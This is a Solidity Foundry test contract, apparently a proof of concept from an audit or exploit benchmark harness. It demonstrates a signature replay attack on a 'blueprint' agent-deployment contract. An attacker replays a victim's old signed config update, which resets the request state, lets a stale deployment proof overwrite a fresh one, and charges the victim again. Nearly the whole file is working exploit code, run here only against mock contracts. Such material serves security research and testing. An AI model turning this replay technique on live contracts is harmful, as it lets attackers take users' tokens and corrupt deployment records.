// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_112_L02_r1 is ExhibitHarness {
    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100);
    }

    function _createAndPickup(address alice) private returns (bytes32 requestID) {
        vm.prank(alice);
        requestID = blueprint.createAgentWithToken(
            projectId, "proposal", address(0), "server", address(mockToken)
        );

        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(projectId, requestID);
    }

    function _signConfig(uint256 pk, string memory cfg) private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(
            projectId, cfg, "app.crestal.network"
        );
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        return abi.encodePacked(r, s, v);
    }

    function _updateWithSig(
        address caller,
        bytes32 requestID,
        string memory cfg,
        bytes memory sig
    ) private {
        vm.prank(caller);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), projectId, requestID, cfg, sig
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        uint256 alicePk = 0xA11CE;
        address alice = vm.addr(alicePk);
        address bob = address(0xB0B);

        _setupPayment();

        mockToken.mint(alice, 1000);
        vm.prank(alice);
        mockToken.approve(address(blueprint), 1000);

        _victim(alice);
        _attacker(bob);
        _protocol(address(blueprint));

        bytes32 requestID = _createAndPickup(alice);

        string memory oldCfg = "old-config";
        string memory newCfg = "new-config";
        bytes memory oldSig = _signConfig(alicePk, oldCfg);
        bytes memory newSig = _signConfig(alicePk, newCfg);

        _updateWithSig(bob, requestID, oldCfg, oldSig);
        _updateWithSig(bob, requestID, newCfg, newSig);

        vm.prank(workerAddress);
        blueprint.submitProofOfDeployment(projectId, requestID, "new-proof");
        assertEq(blueprint.getDeploymentProof(requestID), "new-proof");

        // Replay the old signed update; this resets GeneratedProof -> Pickup.
        _updateWithSig(bob, requestID, oldCfg, oldSig);

        // Worker can now overwrite the fresh proof with a stale one.
        vm.prank(workerAddress);
        blueprint.submitProofOfDeployment(projectId, requestID, "stale-proof");

        assertEq(blueprint.getDeploymentProof(requestID), "stale-proof");
        assertEq(mockToken.balanceOf(alice), 700);
    }
}
